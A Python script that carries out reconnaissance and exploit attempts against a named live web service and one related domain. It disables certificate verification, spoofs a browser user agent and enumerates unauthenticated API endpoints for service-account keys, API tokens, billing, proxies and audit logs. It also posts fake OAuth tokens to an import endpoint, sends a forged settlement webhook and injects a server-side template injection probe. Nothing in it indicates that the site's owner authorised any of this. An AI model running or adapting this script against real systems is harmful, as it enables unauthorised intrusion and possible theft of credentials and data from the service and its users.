import json, ssl, urllib.request, urllib.error
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36"
def http(url, method="GET", data=None, headers=None, timeout=20):
    h={"User-Agent":UA}
    if headers: h.update(headers)
    req=urllib.request.Request(url, data=data, method=method, headers=h)
    try:
        r=urllib.request.urlopen(req, timeout=timeout, context=CTX); b=r.read(3000)
        return r.status, dict(r.headers), b
    except urllib.error.HTTPError as e:
        try: b=e.read(3000)
        except Exception: b=b""
        return e.code, dict(e.headers), b
    except Exception as e:
        return 0, {}, repr(e).encode()
def show(tag, s, b, hdrs=None):
    extra=""
    if hdrs:
        extra=" loc="+str(hdrs.get("Location") or hdrs.get("location") or "")[:120]+" allow="+str(hdrs.get("Allow") or hdrs.get("allow") or "")
    print(f"[{tag}] {s} len={len(b)}{extra} :: {b[:400]!r}", flush=True)
B="https://g.hotkey.top"
print("IP:", http("https://api.ipify.org")[2][:40], flush=True)
for u in ["/", "/login", "/api/session", "/api/me", "/api/announcement/latest"]:
    try:
        s,h,b=http(B+u); show(u, s, b, h)
    except Exception as e: print(u, "EXC", repr(e))
for body in [{"text":"[]","on_existing":"skip"},{"text":"{}"},{"refresh_token":"1//x","client_id":"c","client_secret":"s"}]:
    try:
        s,h,b=http(B+"/api/accounts/import-tokens","POST",json.dumps(body).encode(),{"Content-Type":"application/json","Origin":B,"Referer":B+"/"}); show("import-tokens "+str(body)[:40], s, b, h)
    except Exception as e: print("import EXC", repr(e))
for u in ["/api/webhook-settings","/api/webhook-settings/logs?limit=3","/api/service-account-key","/api/api-tokens","/api/billing-accounts","/api/accounts","/api/domains","/api/principals","/api/proxies","/api/turnstile-config","/api/upload-settings","/api/audit-logs"]:
    try:
        s,h,b=http(B+u); show(u, s, b, h)
    except Exception as e: print(u, "EXC", repr(e))
try:
    s,h,b=http(B+"/api/webhooks/bgg/settlement","POST",json.dumps({"event":"test","data":{}}).encode(),{"Content-Type":"application/json"}); show("bgg-settlement", s, b, h)
except Exception as e: print("bgg EXC", repr(e))
try:
    s,h,b=http("https://1keys.ai/api/auth/me"); show("1keys auth/me", s, b, h)
except Exception as e: print("1keys EXC", repr(e))
try:
    print("NEXT: import-tokens with invalid json / ssti text")
    s,h,b=http(B+"/api/accounts/import-tokens","POST",b'{"text":"{{7*7}}","on_existing":"skip"}',{"Content-Type":"application/json"}); show("import ssti", s, b, h)
except Exception as e: print("EXC", repr(e))
